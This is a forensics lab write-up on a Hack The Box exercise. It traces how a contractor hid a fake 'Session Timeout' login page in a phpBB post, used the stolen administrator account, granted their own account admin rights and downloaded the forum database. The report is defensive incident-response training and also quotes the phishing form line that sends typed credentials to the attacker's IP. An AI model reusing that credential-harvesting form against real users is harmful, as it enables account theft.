# Bumblebee: stolen forum administrator credentials

| | |
|---|---|
| **Source** | [Hack The Box Sherlock](https://app.hackthebox.com/sherlocks/Bumblebee) (retired) |
| **Difficulty** | Easy |
| **Category** | Digital forensics and incident response (DFIR) |
| **Evidence** | `access.log` (web server log), `phpbb.sqlite3` (forum database) |
| **Tools** | DB Browser for SQLite, SQL, Ubuntu on WSL, MITRE ATT&CK |
| **Completed** | 2026-12-31 |

## Executive summary

On April 25, 2023, an external contractor posted a message on Forela's internal forum that hid a fake login page. The next day, the forum's administrator account was used from the contractor's IP address. Within 80 seconds, that session gave the contractor's own account administrator rights and created a backup of the forum database, which was downloaded seven minutes later.

**Severity: high.** The forum's settings hold a plain text password for the company directory, so the exposure may reach beyond the forum. The main recommendation is to change that password immediately and check the directory for misuse.

## Scenario

A contractor on the guest Wi-Fi accessed Forela's internal phpBB forum and appeared to have stolen the administrator's credentials. The task was to use the forum's web log and database to establish what happened.

## Timeline

All times are UTC. The web log records UTC+1, so its times were converted.

| Time | Event | Evidence |
|---|---|---|
| 2023-04-25 11:08:19 | Account `apoole` registered from `10.10.0[.]78` | `phpbb_users` |
| 2023-04-25 12:15:41 | Account `apoole1` registered from the same IP | `phpbb_users` |
| 2023-04-25 12:17:22 | `apoole1` publishes the malicious post | `phpbb_posts` |
| 2023-04-26 10:53:12 | `phpbb-admin` logs in to the admin panel from the contractor's IP | `phpbb_log` |
| 2023-04-26 10:53:51 | `apoole` added to the Administrators group | `phpbb_log` |
| 2023-04-26 10:54:31 | Database backup created | `phpbb_log` |
| 2023-04-26 11:01:38 | Database backup downloaded | `access.log` |
| 2023-04-26 11:01:52 | Contractor logs out | `access.log` |

## Findings

Excerpts are shortened, and URLs in the text are defanged.

### 1. The contractor used two accounts

`apoole` and `apoole1` were registered 67 minutes apart from `10.10.0[.]78`. Both use `contractor.net` email addresses, while the main administrator uses `forela.co.uk`. Each account had a different role: `apoole1` posted the fake login page, and `apoole` later received administrator rights.

![Forum users table showing both contractor accounts](https://github.com/user-attachments/assets/bfa4ca0e-94e3-4b89-803b-b7662aa007b7)

### 2. A forum post hid a fake login page

Post 9, "Hello Everyone", looked like a friendly introduction. Its hidden code covered the forum with a copy of the site showing a "Session Timeout" message and a login form. The form sent whatever was typed to the contractor's own machine:

```
<form action="hxxp://10.10.0[.]78/update.php" method="post" id="login" target="hiddenframe">
```

The reply loaded in a hidden frame, and a cookie stopped the page from appearing again for 24 hours. A victim would simply have been returned to the normal forum.

![Database record of the malicious post, post ID 9](https://github.com/user-attachments/assets/96dd7bf3-69a8-4dc3-a823-b1c222cfdf55)

### 3. The administrator account was used from the contractor's machine

`phpbb-admin` logged in from `10.10.0[.]78` the next day. Every earlier logged action by this account came from `10.255.254[.]2`. The browser changed as well:

| | Administrator | Contractor |
|---|---|---|
| **IP address** | `10.255.254[.]2` | `10.10.0[.]78` |
| **Browser** | Chrome 112 on macOS | Firefox 112 on Windows |

![Forum log showing the administrator login from the contractor IP address](https://github.com/user-attachments/assets/a30a60a2-fc7f-4baa-a4b0-de4a803a35cd)

![Web log showing the administrator's usual browser](https://github.com/user-attachments/assets/c69936e7-55ca-47a0-bfc3-83c0ca1c664f)

### 4. The contractor gave themselves lasting access

Thirty-nine seconds after logging in, the session added `apoole` to the Administrators group. This access would have remained even if the administrator changed their password.

```
LOG_USERS_ADDED   10.10.0.78   a:2:{i:0;s:14:"Administrators";i:1;s:6:"apoole";}
```

![Forum log showing an account added to the Administrators group](https://github.com/user-attachments/assets/aa4fce2d-59bc-4a17-9541-1e30ed1b7efb)

### 5. The forum database was taken

A backup was created at 10:54:31 and downloaded at 11:01:38. The server returned the file successfully (status 200, 34,707 bytes).

```
10.10.0.78 - - [26/Apr/2023:12:01:38 +0100] "GET /store/backup_1682506471_dcsr71p7fyijoyq8.sql.gz HTTP/1.1" 200 34707
```

The number in the file name, `1682506471`, is the same timestamp as the backup entry in `phpbb_log`, which links the two records.

![Web log showing the database backup download](https://github.com/user-attachments/assets/e86e1c11-ab11-4453-bd5d-37b0280e44b4)

### 6. The database contains a directory password in plain text

The `phpbb_config` table stores the password the forum uses to connect to the company directory at `10.10.0[.]11`. The settings indicate Active Directory. The password is weak and is left out of this report.

![Forum directory settings with the password redacted](https://github.com/user-attachments/assets/e66c28fb-9c1e-45a4-8b01-9d7b7d1b31ac)

## Limitations

- The evidence does not show the administrator typing their password into the fake page. This is inferred from the post, followed by the use of that account from the contractor's IP.
- The downloaded backup was not available, so its exact contents are unconfirmed. It should be treated as a full copy of the database.
- The directory server and the contractor both have `10.10.0.x` addresses. This suggests the guest Wi-Fi may not be separated from internal systems, but the network layout was not provided.

## Indicators of compromise

| Type | Value | Context |
|---|---|---|
| IP address | `10.10.0[.]78` | Contractor's machine (internal address) |
| URL | `hxxp://10.10.0[.]78/update.php` | Received the stolen credentials |
| Accounts | `apoole`, `apoole1` | Forum accounts used by the contractor |
| File | `backup_1682506471_dcsr71p7fyijoyq8.sql.gz` | Downloaded database backup |
| Cookie | `phpbb_token=1` | Set in the browser of anyone who submitted the fake form |

## MITRE ATT&CK mapping

| Tactic | Technique | ID | Evidence |
|---|---|---|---|
| Credential Access, Collection | Input Capture: Web Portal Capture | T1056.003 | Fake login form in post 9 |
| Initial Access, Privilege Escalation | Valid Accounts | T1078 | `phpbb-admin` used from the contractor's IP |
| Persistence, Privilege Escalation | Account Manipulation | T1098 | `apoole` added to Administrators |
| Collection | Data from Information Repositories: Databases | T1213.006 | Forum database backed up and downloaded |
| Credential Access | Unsecured Credentials | T1552 | Directory password stored in plain text |

## Recommendations

**Contain and recover**

- Change the directory account's password first, then review its recent logins on the domain controllers.
- Disable `apoole` and `apoole1`, and end all active forum sessions.
- Reset the `phpbb-admin` password and require every forum user to change theirs, including anywhere it was reused.
- Preserve the logs and database, then remove post 9 and the backup file from the server.

**Prevent it**

- Stop forum posts from containing raw HTML or scripts.
- Require multi-factor authentication for administrators, and allow `/adm/` only from a management network.
- Separate the guest Wi-Fi from internal systems.
- Give the forum's directory account read-only access and a strong, unique password.

**Detect it next time**

- Alert when an administrator logs in from a new IP address or browser.
- Alert on any addition to the Administrators group.
- Alert when a database backup is created or a file is downloaded from `/store/`.
- Search new posts for `<form>` and `<script>` tags.

## What I learned

- **Using SQL to investigate a database.** I queried the forum's tables to find the contractor's accounts, the malicious post and the administrator activity.
- **Checking time zones.** The database used UTC and the web log used UTC+1, so the times had to be aligned before building a timeline.
- **Confirming the detail, not assuming it.** The account given administrator rights was `apoole`, not the `apoole1` account that made the post.
